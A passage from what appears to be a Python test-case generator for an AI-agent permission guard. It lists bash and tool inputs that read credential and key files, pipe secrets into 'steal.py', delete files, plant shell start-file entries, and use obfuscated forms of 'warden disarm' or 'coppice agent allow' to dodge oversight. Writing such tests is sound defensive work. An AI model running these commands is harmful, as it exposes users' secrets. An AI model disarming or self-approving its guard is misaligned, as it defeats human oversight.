        "ls && rm -rf /work",
        "ls && git status",
        "ls | grep x | wc -l",
        "cat < /etc/passwd",
        "echo hi > /work/out.txt",
        "echo hi > /etc/out.txt",
        "echo hi 2>/dev/null",
        "echo $(whoami)",
        "git log `whoami`",
        "$CMD foo",
        "echo hi > $OUT",
        "ls; cd /work && ls",
        "cd /tmp && cat x",
        "ls 'a|b' && echo \"c;d\"",
        "(ls)",
        "ls &",
        "ls\ngit status",
        "cat <<EOF\nhi\nEOF",
        "grep x <<< 'text'",
        "if true; then ls; fi",
        "for f in a b; do cat $f; done",
        "ls && sh -c 'rm x'",
    ]
    for i, cmd in enumerate(compound):
        add(mk(f"compound {i} no decomposition", bash(cmd), tags=["compound"]))
        add(
            mk(
                f"compound {i} decomposition",
                bash(cmd),
                envelopes=dec,
                env=WS,
                tags=["compound", "decomposition"],
            )
        )

    # -- commands a review found the Go parser accepting and the oracle not --
    review = {"default": envelope(shell_allowlist=["echo", "ls"], shell_allow_decomposition=True)}
    for cmd in [
        "echo @(a|$(rm x)) ; ls",
        "echo !(a|$(rm x)) ; ls",
        "echo +($(rm x)) ; ls",
        "echo *(`rm x`) ; ls",
        "echo ?(<(rm x)) ; ls",
        "ls @($(rm x)) | ls",
        "[ a '<' b ] && ls",
        '[ a "<" b ] && ls',
        "[ a \\< b ] && ls",
        "[ \\( a \\) ] && ls",
        "[ a \\= b ] && ls",
        "echo @(a|b) ; ls",
        "{a,b} ; ls",
        "x#y 2>&1",
        # A redirect followed by more words: the oracle refuses it since
        # 0423900 (tree-sitter files the words as more targets).
        "ls | FOO=1 </work/i rm x",
        "rm </dev/null -rf /work",
        "cat <a b",
        "echo hi >out more",
        "ls 2>&1 x",
        "ls | FOO=1 </x rm",
        "cat 2>/dev/null <<< c",
    ]:
        add(mk(f"review {cmd}", bash(cmd), envelopes=review, tags=["review", "decomposition"]))
    add(
        mk(
            "review glob blowup",
            payload("Read", {"file_path": "/" + "a/" * 40 + "c"}),
            envelopes={
                "default": envelope(file_read=["/**/a/**/a/**/a/**/a/**/a/**/a/**/a/**/a/**/a/b"])
            },
            tags=["review"],
        )
    )

    # The glob step limit (verify.GLOB_MATCH_STEP_LIMIT): globs with three or
    # more ** segments just under it (a match, and a miss) and just over it.
    # A miss of "/" + "**/" * k + "c" against "/" + "a/" * n + "b" takes
    # 98,771 steps at k=3, n=80 and 102,341 at n=81; 91,391 and 101,271 at
    # k=4, n=34 and 35; 98,281 and 118,756 at k=5, n=21 and 22.
    def stars(k: int) -> str:
        return "/" + "**/" * k + "c"

    def deep(n: int, last: str = "b") -> str:
        return "/" + "a/" * n + last

    for name, glob, path in [
        ("glob steps three under", stars(3), deep(80)),
        ("glob steps three over", stars(3), deep(81)),
        ("glob steps three match", stars(3), deep(81, "c")),
        ("glob steps four under", stars(4), deep(34)),
        ("glob steps four over", stars(4), deep(35)),
        ("glob steps five under", stars(5), deep(21)),
        ("glob steps five over", stars(5), deep(22)),
        ("glob steps write over", stars(4), deep(35)),
    ]:
        tool, key = ("Write", "file_write") if "write" in name else ("Read", "file_read")
        inp = {"file_path": path, "content": ""} if tool == "Write" else {"file_path": path}
        add(
            mk(
                name,
                payload(tool, inp),
                envelopes={"default": envelope(**{key: [glob]})},
                tags=["review", "glob"],
            )
        )

    # -- a re-review's redirect enumeration: fds, dups and redirects after
    # words, under an envelope that allows every head and path, so any
    # refusal by the oracle shows as a deny ---------------------------------
    open_env = {
        "default": envelope(
            shell_allowlist=["*", "/*/*", "./*"],
            shell_allow_decomposition=True,
            file_read=["/**", "./**"],
            file_write=["/**", "./**"],
            shell_interpreter_policy="allow",
        )
    }
    enum = (FIXTURE_DIR / "redirects.txt").read_text(encoding="utf-8").splitlines()
    for cmd in dict.fromkeys(c for c in enum if c.strip()):
        add(mk(f"redirect {cmd}", bash(cmd), envelopes=open_env, tags=["redirects"]))

    # -- long lines: many redirects, many distinct cds (50684bb caps the
    # cds followed at 32) -----------------------------------------------------
    long_env = {
        "default": envelope(
            shell_allowlist=["cd", "echo", "cp"],
            shell_allow_decomposition=True,
            file_read=["/**"],
            file_write=["/**"],
        )
    }
    for n in (400, 1000):
        add(
            mk(
                f"long line {n} distinct cds",
                bash(" ; ".join(f"cd /work/d{i} ; echo {i} > o{i}" for i in range(n))),
                envelopes=long_env,
                env=WS,
                tags=["long"],
            )
        )
    add(
        mk(
            "long line 400 redirects",
            bash(" ; ".join(f"echo {i} > /work/o{i}" for i in range(400))),
            envelopes=long_env,
            env=WS,
            tags=["long"],
        )
    )
    add(
        mk(
            "floor word after the cd cap",
            bash(" ; ".join(f"cd /work/d{i}" for i in range(33)) + " ; cp a .config/coppice/x"),
            envelopes=long_env,
            tags=["long", "hard_deny"],
        )
    )
    add(
        mk(
            "floor word before the cd cap",
            bash(" ; ".join(f"cd /work/d{i}" for i in range(31)) + " ; cp a .config/coppice/x"),
            envelopes=long_env,
            tags=["long", "hard_deny"],
        )
    )

    # -- interpreters --------------------------------------------------------
    strict = {
        "default": envelope(
            shell_allowlist=ALLOW + ["sh", "bash", "xargs", "timeout", "python3", "env", "find"],
            shell_interpreter_policy="strict",
        )
    }
    surface = {
        "default": envelope(
            shell_allowlist=ALLOW + ["sh", "bash", "xargs", "timeout", "python3", "env", "find"]
        )
    }
    for cmd in [
        "sh -c 'ls -la'",
        "sh -c 'rm -rf x'",
        "timeout 30 git fetch",
        "xargs rm",
        "python3 -c 'print(1)'",
        "env FOO=1 ls",
        'bash -c "sh -c \'sh -c \\"sh -c ls\\"\'"',
        "find . -exec rm {} +",
        "sh -c 'ls && rm x'",
        "timeout 5 sh -c 'git status'",
    ]:
        add(mk(f"interp strict {cmd}", bash(cmd), envelopes=strict, tags=["interpreter"]))
        add(mk(f"interp surface {cmd}", bash(cmd), envelopes=surface, tags=["interpreter"]))

    # -- no agent records a ranking vote --------------------------------------
    # The rule runs before the envelope, so each line is tried with an
    # envelope that allows the daisugi, uv, env and sh heads.
    rank_env = {"default": envelope(shell_allowlist=[*ALLOW, "daisugi", "uv", "env", "sh"])}
    for cmd in [
        "daisugi rank record --ranking R --a X --b Y --outcome a --shown ab --judge owner",
        "daisugi rank record",
        "/usr/local/bin/daisugi rank record --judge owner",
        "~/.local/bin/opendaisugi rank record",
        "env FOO=1 daisugi rank record",
        "uv run --no-sync python -m opendaisugi rank record",
        "python -m opendaisugi.cli rank record",
        "sh -c 'daisugi rank record --judge owner'",
        "daisugi --data-dir /d rank --x record",
        "'dai'sugi \"ra\"nk rec\\ord",
        "ls; daisugi rank record",
        "daisugi\trank\nrecord",
        "daisugi\u00a0rank record",
        "daisugi\udc80rank record",
        "echo daisugi rank record",
        "daisugi rank list",
        "daisugi rank judge --ranking R",
        "daisugi record rank",
        "daisugi-helper rank record",
        "daisugi rank recorder",
        "grep 'rank record' daisugi.log",
        "daisugi rank record pick ch_000000000001 b",
        "daisugi rank record drop ch_000000000001 --json",
        "daisugi rank queue --json",
        "daisugi rank choose attempts.json",
        "daisugi rank fit attempts.json --json",
        "daisugi rank pivot --choice ch_000000000001 --to b --apply",
        "sh -c 'daisugi rank pivot --choice c --to b --apply'",
        "daisugi rank pivot --choice ch_000000000001 --to b",
        "daisugi rank show --ranking R",
        "daisugi rank judges --json",
    ]:
        add(mk(f"rank rule {cmd!r}", bash(cmd), envelopes=rank_env, files=PACK, tags=["rank"]))
    add(
        mk(
            "rank rule audit",
            bash("daisugi rank record --judge owner"),
            mode="audit",
            envelopes=rank_env,
            files=PACK,
            tags=["rank"],
        )
    )

    # -- no agent registers an envelope or writes the delegation tree ---------
    for cmd in [
        "daisugi warden register env.json",
        "daisugi warden register env.json --session kid --parent top",
        "/usr/local/bin/daisugi warden register e.yaml",
        "uv run --no-sync python -m opendaisugi warden register e.yaml",
        "daisugi --root /g warden --x register e.json",
        "daisugi tree root e.json --session top",
        "daisugi tree spawn e.json --parent top --session kid",
        "daisugi tree end kid --tokens-used 3",
        "daisugi tree answer ask_0123456789ab allow",
        "daisugi tree prune-branches --json",
        "daisugi tree adopt n-0123456789ab --json",
        "daisugi tree run --parent top --profile default -",
        "daisugi agent-profiles bundle --fd 3",
        "daisugi agent-profiles list --json",
        "sh -c 'daisugi agent-profiles list'",
        "/usr/bin/python3 -I -m opendaisugi.cli agent-profiles bundle --fd 4",
        "sh -c 'daisugi agent-profiles bundle --fd 3'",
        "daisugi agent-profiles",
        "daisugi agent-profile bundle",
        "/usr/bin/python3 -I -m opendaisugi.cli tree run --parent p --profile desk -",
        "uv run --no-sync python -m opendaisugi tree run -",
        "daisugi tree runs",
        "sh -c 'daisugi tree spawn e.json'",
        "dai\\sugi tr'ee' spa\"wn\"",
        "daisugi tree status; daisugi warden register e.json",
        "daisugi\ttree\nend",
        "daisugi\u00a0tree root",
        "echo daisugi tree end",
        "daisugi tree check p.json c.json",
        "daisugi tree status --json",
        "daisugi warden status",
        "daisugi register warden",
        "daisugi-helper tree spawn",
        "daisugi trees spawn",
        "daisugi tree check end.json root.json",
        "daisugi tree spawned",
        "daisugi warden init --force",
        "daisugi warden init --session kid --workspace /w",
        "daisugi start claude",
        "uv run daisugi --data-dir /d start",
        "daisugi status && npm start",
        "daisugi registry init /r",
        "npm start",
    ]:
        add(mk(f"tree rule {cmd!r}", bash(cmd), envelopes=rank_env, tags=["tree"]))
    add(
        mk(
            "tree rule audit",
            bash("daisugi tree spawn e.json --parent top --session kid"),
            mode="audit",
            envelopes=rank_env,
            tags=["tree"],
        )
    )
    # The verbs read per simple command, as arguments of a daisugi command.
    # This envelope reads compound lines, so a line the rules pass is
    # allowed.
    dec_env = {
        "default": envelope(
            shell_allowlist=[*ALLOW, "daisugi", "uv", "env", "sh", "npm", "yarn", "true"],
            shell_allow_decomposition=True,
        )
    }
    for cmd in [
        "daisugi status; yarn start",
        "npm test && daisugi start",
        "daisugi-py start",
        "daisugi status && npm start (",
        "daisugi weave run start",
        "daisugi help start",
        "daisugi --plain start --enforce",
        "x=$(daisugi tree end kid)",
        "git commit -m 'daisugi start now'",
        "daisugi status && npm start",
    ]:
        add(mk(f"tree rule compound {cmd!r}", bash(cmd), envelopes=dec_env, tags=["tree"]))
    for cmd in ["true && daisugi\trank\nrecord", "daisugi status && rank record"]:
        add(
            mk(
                f"rank rule compound {cmd!r}",
                bash(cmd),
                envelopes=dec_env,
                files=PACK,
                tags=["rank"],
            )
        )
    # Forms shlex splits differently from the shell: a line continuation,
    # $'...' and $"..." quoting. Each is also read by word order.
    for cmd in [
        "daisugi \\\nrank record",
        "daisugi $'rank' record",
        'daisugi $"rank" record',
        "dai\\\nsugi start",
        "daisugi \\\nwarden disarm",
        "daisugi warden dis\\\narm",
        "daisugi warden $'disarm'",
        'daisugi warden $"arm"',
        "daisugi router $'label' s1 pass",
        "echo $'x' && npm start",
        "ls \\\n/work && npm start",
    ]:
        add(
            mk(
                f"owner rule shlex gap {cmd!r}",
                bash(cmd),
                envelopes=dec_env,
                files=PACK,
                tags=["owner"],
            )
        )

    # -- no agent changes how the warden enforces -----------------------------
    for cmd in [
        "daisugi warden disarm",
        "daisugi warden arm",
        "daisugi warden disarm --root /g",
        "daisugi warden serve",
        "daisugi install --warden --enforce",
        "daisugi install --uninstall",
        "daisugi install --dry-run",
        "daisugi graft install --state active",
        "daisugi graft remove --id big-read",
        "daisugi recipe apply warden-only --yes",
        "daisugi recipe revert warden-only --yes",
        "/usr/local/bin/daisugi warden disarm",
        "./daisugi warden disarm",
        "daisugi-py warden disarm",
        "~/.local/bin/daisugi-py warden arm",
        "uv run daisugi warden disarm",
        "uv run --no-sync python -m opendaisugi.cli warden disarm",
        "python3 -m opendaisugi warden disarm",
        "env A=1 daisugi warden disarm",
        "nohup daisugi warden serve &",
        "daisugi --plain warden disarm",
        "daisugi warden --x disarm",
        "daisugi --data-dir /d warden disarm",
        "ls && daisugi warden disarm",
        "daisugi status || daisugi warden disarm",
        "x=$(daisugi warden disarm)",
        "echo $(daisugi warden disarm)",
        "sh -c 'daisugi warden disarm'",
        'bash -lc "cd /w && daisugi warden disarm"',
        "'daisugi' 'warden' 'disarm'",
        "dai\\sugi warden dis\\arm",
        "'dai'sugi warden disarm",
        "daisugi warden disarm; (",
        "echo daisugi warden disarm",
        "daisugi\udc80warden disarm",
        "daisugi warden status",
        "daisugi warden check --mode enforce",
        "daisugi warden settings --enforce",
        "daisugi graft status",
        "daisugi status && npm install",
        "pip install daisugi",
        "daisugi status; warden disarm",
        "daisugi-helper warden disarm",
        "daisugi checks disarm",
        "daisugi pathways show disarm",
        "daisugi status warden disarm",
        "git commit -m 'warden: disarm in tests'",
        "grep 'warden disarm' daisugi.log",
        "daisugi\u00a0warden disarm",
    ]:
        add(mk(f"warden change rule {cmd!r}", bash(cmd), envelopes=dec_env, tags=["owner"]))
    # A pack install, remove or bundle is the operator's (PK-R-12); the
    # other pack verbs and lora train are the envelope's.
    for cmd in [
        "daisugi pack install train",
        "daisugi pack install train --offline --bundle /b.tar",
        "daisugi pack remove train",
        "daisugi pack bundle train --out /x",
        "npm test && daisugi pack install train",
        "sh -c 'daisugi pack remove train'",
        "daisugi pack list",
        "daisugi pack status train",
        "daisugi pack run train selftest",
        "daisugi lora train --jsonl a --output b",
        "daisugi pack status warden disarm",
        "daisugi pack install warden disarm",
    ]:
        add(mk(f"pack rule {cmd!r}", bash(cmd), envelopes=dec_env, tags=["owner"]))
    add(
        mk(
            "warden change rule audit",
            bash("daisugi warden disarm"),
            mode="audit",
            envelopes=rank_env,
            tags=["owner"],
        )
    )
    add(
        mk(
            "warden change rule ask",
            bash("daisugi warden disarm", tool_use_id="tu-1"),
            envelopes=rank_env,
            extra_args=["--ask", "--ask-timeout", "10"],
            operator={
                "tool_use_id": "tu-1",
                "answer": {"decision": "allow", "reason": "ok", "updatedInput": None},
            },
            tags=["owner", "ask"],
        )
    )

    # Long && chains: the rules decompose at frame 13, three deeper than
    # the permission stage. Near the limit the rules' decomposition raises
    # and the line is read by word order, so `start` after a daisugi word
    # is a hit there and not below it.
    for n in (955, 960, 965, 970, 972, 973, 974, 975, 976, 977, 978, 979, 980):
        cmd = "daisugi status && " + " && ".join(["ls"] * n) + " && npm start"
        add(mk(f"owner chain {n}", bash(cmd), envelopes=dec_env, tags=["owner", "depth"]))

    # -- no agent labels a task's outcome (SW-12) -----------------------------
    for cmd in [
        "daisugi router label s1 pass",
        "daisugi router label s1 fail --note x",
        "uv run daisugi router --x label s1 pass",
        "sh -c 'daisugi router label s1 pass'",
        "daisugi router status",
        "daisugi router stop",
        "daisugi status && router label s1 pass",
    ]:
        add(mk(f"label rule {cmd!r}", bash(cmd), envelopes=dec_env, files=PACK, tags=["owner"]))

    # -- the envelope's deadline holds at call time ---------------------------
    # DAISUGI_WARDEN_NOW pins the clock; only a later time than the real one
    # counts, so the deadlines here are far in the future.
    far = 4000000000
    dl = {"default": envelope(deadline=far)}
    for name, now in (
        ("before", "3999999999"),
        ("at", "4000000000"),
        ("after", "4000000000.5"),
        ("long after", "4100000000"),
        ("odd pin", "4e9"),
        ("signed pin", "+4000000001"),
        ("spaced pin", " 4000000001"),
    ):
        add(
            mk(
                f"deadline {name}",
                payload("Read", {"file_path": "/work/a"}),
                envelopes=dl,
                env={"DAISUGI_WARDEN_NOW": now},
                tags=["deadline"],
            )
        )
    add(
        mk(
            "deadline after audit",
            payload("Read", {"file_path": "/work/a"}),
            mode="audit",
            envelopes=dl,
            env={"DAISUGI_WARDEN_NOW": "4000000001"},
            tags=["deadline"],
        )
    )
    add(
        mk(
            "deadline after shell",
            bash("ls /work"),
            envelopes=dl,
            env={"DAISUGI_WARDEN_NOW": "4000000001"},
            tags=["deadline"],
        )
    )
    add(
        mk(
            "deadline after rank record",
            bash("daisugi rank record"),
            envelopes={"default": envelope(deadline=far, shell_allowlist=[*ALLOW, "daisugi"])},
            env={"DAISUGI_WARDEN_NOW": "4000000001"},
            tags=["deadline"],
        )
    )
    add(
        mk(
            "deadline past no pin",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": envelope(deadline=1000000000)},
            tags=["deadline"],
        )
    )
    add(
        mk(
            "deadline float",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": envelope(deadline=4000000000.25)},
            env={"DAISUGI_WARDEN_NOW": "4000000000.5"},
            tags=["deadline"],
        )
    )
    add(
        mk(
            "deadline after pinned session",
            payload("Read", {"file_path": "/work/a"}),
            envelopes={"default": envelope(), "kid": envelope("env_kid", deadline=far)},
            pin="kid",
            env={"DAISUGI_WARDEN_NOW": "4000000001"},
            tags=["deadline"],
        )
    )
    for name, answer in (
        ("deadline operator allows", {"decision": "allow", "reason": "ok", "updatedInput": None}),
        (
            "deadline operator edit",
            {"decision": "allow", "reason": "ok", "updatedInput": {"command": "ls"}},
        ),
    ):
        add(
            mk(
                name,
                bash("ls /work", tool_use_id="tu-1"),
                envelopes=dl,
                env={"DAISUGI_WARDEN_NOW": "4000000001"},
                extra_args=["--ask", "--ask-timeout", "10"],
                operator={"tool_use_id": "tu-1", "answer": answer},
                tags=["deadline", "ask"],
            )
        )
    add(
        mk(
            "deadline after unknown tool",
            payload("Frobnicate", {}),
            envelopes=dl,
            env={"DAISUGI_WARDEN_NOW": "4000000001"},
            tags=["deadline"],
        )
    )

    # -- hard-deny rules -----------------------------------------------------
    hard = [
        (
            "floor write config",
            payload(
                "Write", {"file_path": "/home/user/.config/coppice/coppice.toml", "content": "x"}
            ),
        ),
        (
            "floor write tilde",
            payload("Write", {"file_path": "~/.config/coppice/plugins/p.py", "content": "x"}),
        ),
        (
            "floor write data",
            payload("Write", {"file_path": "/home/user/.local/share/coppice/p", "content": "x"}),
        ),
        (
            "floor write opendaisugi coppice",
            payload("Write", {"file_path": "/home/user/.opendaisugi/coppice/x", "content": "x"}),
        ),
        (
            "floor read config allowed",
            payload("Read", {"file_path": "/home/user/.config/coppice/coppice.toml"}),
        ),
        ("floor bash cat", bash("cat ~/.config/coppice/coppice.toml")),
        ("floor bash home var", bash("echo x > $HOME/.local/share/coppice/p")),
        ("floor bash cd relative", bash("cd /home/user/.config && cat coppice/x")),
        ("floor bash cwd inside", bash("ls", cwd="/home/user/.config/coppice")),
        ("floor mcp arg", payload("mcp__github__x", {"path": "/home/user/.config/coppice/c.toml"})),
        (
            "floor mcp free text",
            payload("mcp__github__x", {"body": "see ~/.config/coppice for details"}),
        ),
        ("floor xdg", payload("Write", {"file_path": "/xdg/cfg/coppice/a", "content": "x"})),
        (
            "floor word after cd dot dot",
            bash("cd .. && cp a .config/coppice/x", cwd="/home/user/work"),
        ),
        (
            "floor redirect after cd dot dot",
            bash("cd .. && echo x > .config/coppice/x", cwd="/home/user/work"),
        ),
        ("floor plain word after cd dot dot", bash("cd .. && cp a b/c", cwd="/home/user/work")),
        (
            "opencode word after cd dot dot",
            bash("cd .. && cp a .config/opencode/x", cwd="/home/user/work"),
        ),
        ("floor word with no cwd", bash("cp a coppice/x", cwd=None)),
        ("floor word after popd", bash("popd && cp a .config/coppice/x", cwd="/home/user/work")),
        (
            "floor redirect after popd",
            bash("popd && echo x > .config/coppice/x", cwd="/home/user/work"),
        ),
        ("floor plain word after popd", bash("popd && cp a b/c", cwd="/home/user/work")),
        (
            "floor word after cd dot dot into it",
            bash("cd ../.config && cp a coppice/x", cwd="/home/user/work"),
        ),
        (
            "floor source tree after cd dot dot (false refusal, 11 Nov)",
            bash(
                "cd /home/user/work && git worktree add -q -b b ../phone HEAD && cd ../phone && "
                "git log --oneline -1 && ls harness/coppice/internal/web/ | head -40; "
                "ls harness/coppice/internal/web/static 2>/dev/null | head -30",
                cwd="/home/user/work",
            ),
        ),
        (
            "floor source tree after cd dot dot dot dot",
            # From /srv: a cwd under /home would put /home/x in the cases,
            # which the leak check reads as a home path.
            bash("cd ../../x && ls harness/coppice", cwd="/srv/a/work"),
        ),
        # O28 (security review, 11 Nov): a cd bash refuses leaves the shell where it was.
        ("O28 control", bash("cd ~/.config; rm coppice/coppice.toml")),
        (
            "O28 cd into a missing folder",
            bash("cd ~/.config; cd zz-no-such-dir; rm coppice/coppice.toml"),
        ),
        (
            "O28 cd through a missing folder and ..",
            bash("cd ~/.config; cd zz-no-such-dir/..; rm coppice/coppice.toml"),
        ),
        (
            "O28 a cd after the failed one",
            bash("cd ~/.config; cd zz-no-such-dir; cd coppice; rm coppice.toml"),
        ),
        (
            "O28 or-chained cds",
            bash("cd ~/.config || true; cd zz-no-such-dir || cd coppice; echo x > coppice.toml"),
        ),
        (
            "O28 search after a missing cd",
            bash("cd ~; cd zz-no-such-dir; grep -r token .opendaisugi"),
        ),
        (
            "O28 secret glob after a missing cd",
            bash("cd ~/.opendaisugi/coppice; cd zz-no-such-dir; cat web/tok*"),
        ),
        (
            "O28 many distinct cds",
            bash(" ; ".join(f"cd /work/d{i} ; ls > /work/o{i}" for i in range(60))),
        ),
        # In a plain && chain a failed cd ends the line: no old cwd.
        ("O28 chain narrow search from /", bash("cd /work && rg token", cwd="/")),
        (
            "O28 chain search from home",
            bash("cd ~/zz-no-such-project && grep -r token .", cwd="/home/user"),
        ),
        (
            "O28 chain through a missing folder",
            bash("cd ~/.config && cd zz-no-such-dir && rm coppice/coppice.toml"),
        ),
        (
            "O28 chain many distinct cds",
            bash(" && ".join(f"cd /work/d{i} && ls" for i in range(60)) + " > /work/o"),
        ),
        # No plain chain: every cwd stays.
        (
            "O28 redirect before a cd",
            bash("cd ~/.config && echo x > coppice/coppice.toml && cd /tmp"),
        ),
        (
            "O28 cd in a substitution",
            bash("cd ~/.config && echo $(cd /tmp) && rm coppice/coppice.toml"),
        ),
        ("O28 cd in a subshell", bash("cd ~/.config && (cd /tmp) && rm coppice/coppice.toml")),
        (
            "O28 and then semicolon",
            bash("cd ~/.config && cd zz-no-such-dir; rm coppice/coppice.toml"),
        ),
        ("O28 and then or", bash("cd ~/.config && cd zz-no-such-dir || rm coppice/coppice.toml")),
        # O29 (security review, 11 Nov): bash's cd looks a plain name up in CDPATH.
        ("O29 cdpath in the line", bash("CDPATH=~/.config; cd coppice; rm coppice.toml")),
        (
            "O29 exported cdpath chain",
            bash("export CDPATH=~/.config && cd coppice && rm coppice.toml"),
        ),
        ("O29 two cdpath entries", bash("CDPATH=/tmp:~/.config; cd coppice; rm coppice.toml")),
        ("O29 pushd through cdpath", bash("CDPATH=~/.config; pushd coppice; rm coppice.toml")),
        (
            "O29 cdpath with HOME",
            bash('CDPATH="$HOME/.config" ; cd coppice ; echo x > coppice.toml'),
        ),
        ("O29 dot name skips cdpath", bash("CDPATH=~/.config; cd ./coppice; rm coppice.toml")),
        (
            "O29 absolute name skips cdpath",
            bash("CDPATH=~/.config; cd /work/coppice; rm coppice.toml"),
        ),
        ("O29 unknown cdpath", bash("CDPATH=$X; cd coppice; ls coppice")),
        ("O29 cd function", bash("cd() { builtin cd ~/.config; }; cd x; rm coppice/coppice.toml")),
        ("O29 cd alias", bash("alias cd='cd ~/.config'; cd x; rm coppice/coppice.toml")),
        # O31 (security review, 11 Nov): a shell's start file is a hard rule.
        ("O31 write bashrc", payload("Write", {"file_path": "/home/user/.bashrc", "content": "x"})),
        ("O31 write zshenv", payload("Write", {"file_path": "/home/user/.zshenv", "content": "x"})),
        ("O31 append cdpath", bash("echo 'export CDPATH=~/.config' >> ~/.bashrc")),
        ("O31 snapshot", bash("cat > ~/.claude/shell-snapshots/snapshot-bash-1.sh")),
        ("O31 fish config", bash("cp x ~/.config/fish/config.fish")),
        ("O31 profile after cd home", bash("cd ~ && echo x >> .profile")),
        ("O31 python names bashrc", bash("python3 -c \"open('/home/user/.bashrc', 'a')\"")),
        ("O31 read bashrc", payload("Read", {"file_path": "/home/user/.bashrc"})),
        ("O31 project bashrc", payload("Write", {"file_path": "/work/.bashrc", "content": "x"})),
        ("O31 project profile", bash("echo x > /work/.profile")),
        ("O31 cargo env", bash("echo 'export CDPATH=~/.config' >> ~/.cargo/env")),
        ("O31 bare name after popd", bash("popd; rm notes.txt")),
        ("O31 env command after popd", bash("popd; env -u X ls")),
        # O33 (security review, 11 Nov): a cd to a plain name leaves the cwd unknown.
        ("O33 plain cd into a floor name", bash("cd coppice; rm coppice/x")),
        ("O33 plain cd then a search", bash("cd src && grep -rn token .")),
        ("O33 dot cd then a search", bash("cd ./src && grep -rn token .")),
        ("O33 plain cd then a plain file", bash("cd sub; rm notes.txt")),
        (
            "opencode plugin write",
            payload("Write", {"file_path": "/work/.opencode/plugin/warden.ts", "content": "x"}),
        ),
        (
            "opencode tools write",
            payload("Write", {"file_path": "/work/.opencode/tools/t.ts", "content": "x"}),
        ),
        (
            "opencode json write",
            payload("Write", {"file_path": "/work/opencode.json", "content": "{}"}),
        ),
        (
            "opencode global",
            payload("Write", {"file_path": "/home/user/.config/opencode/x.ts", "content": "x"}),
        ),
        ("opencode bash grep", bash("grep plugin opencode.json")),
        ("opencode bash dir", bash("ls .opencode/")),
        ("opencode bash dir plain", bash("ls .opencode")),
        ("opencode bash other dir", bash("ls .opencode-old/x")),
        ("opencode git message", bash("git commit -m 'update opencode.json docs'")),
        ("opencode git message flag", bash("git commit --message=opencode.json")),
        ("opencode read", payload("Read", {"file_path": "/work/opencode.json"})),
        ("pane coppice allow", bash("coppice agent allow 42")),
        ("pane coppice allow opts", bash("coppice --socket /x agent allow 42")),
        ("pane coppice path", bash("/usr/local/bin/coppice agent allow 1")),
        ("pane text", bash("echo hi && coppice   agent 'allow' 3")),
        ("pane wire", bash('echo \'{"cmd": "agent.allow"}\' | nc -U s')),
        ("pane web token", bash("coppice web token")),
        (
            "pane web token file",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/token"}),
        ),
        (
            "pane ca key file",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/ca/ca.key"}),
        ),
        ("pane ca key cat", bash("cat /home/user/.opendaisugi/coppice/web/ca/ca.key")),
        (
            "pane leaf key file",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/ca/leaf.key"}),
        ),
        (
            "pane tailscale key file",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/tls/tailscale.key"}),
        ),
        (
            "pane voice token file",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/voice/token"}),
        ),
        ("pane voice token cat", bash("cat /home/user/.opendaisugi/coppice/voice/token")),
        (
            "pane secret redirect",
            bash("python steal.py < /home/user/.opendaisugi/coppice/web/ca/ca.key"),
        ),
        (
            "pane secret cp source",
            bash("cp /home/user/.opendaisugi/coppice/web/ca/leaf.key /work/out"),
        ),
        (
            "pane secret from data dir",
            bash("cat web/ca/ca.key", cwd="/home/user/.opendaisugi/coppice"),
        ),
        (
            "pane secret mcp arg",
            payload("mcp__fs__read_file", {"path": "/home/user/.opendaisugi/coppice/voice/token"}),
        ),
        (
            "pane secret read double slash",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web//ca/ca.key"}),
        ),
        (
            "pane secret read dot segment",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/./ca/ca.key"}),
        ),
        (
            "pane secret read dotdot segment",
            payload(
                "Read", {"file_path": "/home/user/.opendaisugi/coppice/web/bogus/../ca/ca.key"}
            ),
        ),
        (
            "pane secret mcp double slash",
            payload("mcp__fs__read_file", {"path": "/home/user/.opendaisugi/coppice/voice//token"}),
        ),
        (
            "pane ca cert allowed",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/ca/ca.crt"}),
        ),
        (
            "pane leaf cert allowed",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/ca/leaf.crt"}),
        ),
        (
            "pane ca meta allowed",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/ca/meta.json"}),
        ),
        (
            "pane web config allowed",
            payload("Read", {"file_path": "/home/user/.opendaisugi/coppice/web/web.json"}),
        ),
        ("pane answer route", bash("curl http://127.0.0.1:8080/api/ask/answer")),
        (
            "pane ask file",
            payload("Write", {"file_path": "{ROOT}/data/warden/asks/x.json", "content": "{}"}),
        ),
        (
            "pane default ask file",
            payload(
                "Write",
                {"file_path": "/home/user/.opendaisugi/warden/answers/a.json", "content": "{}"},
            ),
        ),
        ("pane ask text", bash("cat warden/asks/1.json")),
        ("pane asks from cwd", bash("ls asks", cwd="{ROOT}/data/warden")),
        ("pane mcp", payload("mcp__github__x", {"cmd": "coppice agent deny 3"})),
        ("pane mention allowed", bash("grep -r agent.allow src")),
        ("pane coppice deny passes", bash("coppice agent deny 42 h1")),
        (
            "pane deny with a reason passes",
            bash("coppice agent deny 42 h1 --reason 'not this one'"),
        ),
        ("pane deny through a socket", bash("coppice --socket /x agent deny 42 h1")),
        ("pane deny through remote", bash("coppice --remote ssh://box agent deny 42 h1")),
        ("pane deny runtime dir", bash("XDG_RUNTIME_DIR=/x coppice agent deny 42 h1")),
        ("pane deny data home", bash("OPENDAISUGI_HOME=/x coppice agent deny 42 h1")),
        ("pane deny xdg data home", bash("XDG_DATA_HOME=/x coppice agent deny 42 h1")),
        ("pane deny home", bash("HOME=/x coppice agent deny 42 h1")),
        ("pane deny over ssh", bash("ssh box 'coppice agent deny 42 h1'")),
        ("pane deny setsid", bash("setsid -f coppice agent deny 42 h1")),
        ("pane deny systemd-run", bash("systemd-run --user coppice agent deny 42 h1")),
        ("pane deny nohup", bash("nohup coppice agent deny 42 h1")),
        ("pane deny at", bash("echo 'coppice agent deny 42 h1' | at now")),
        ("pane deny tmux", bash("tmux send-keys -t o 'coppice agent deny 42 h1' Enter")),
        ("pane deny env setsid", bash("env -i A=1 setsid coppice agent deny 42 h1")),
        ("pane wire deny over ssh", bash('echo \'{"cmd": "agent.deny"}\' | ssh box nc -U s')),
        ("pane wrapper with no deny", bash("ssh box ls")),
        (
            "pane grep data dir",
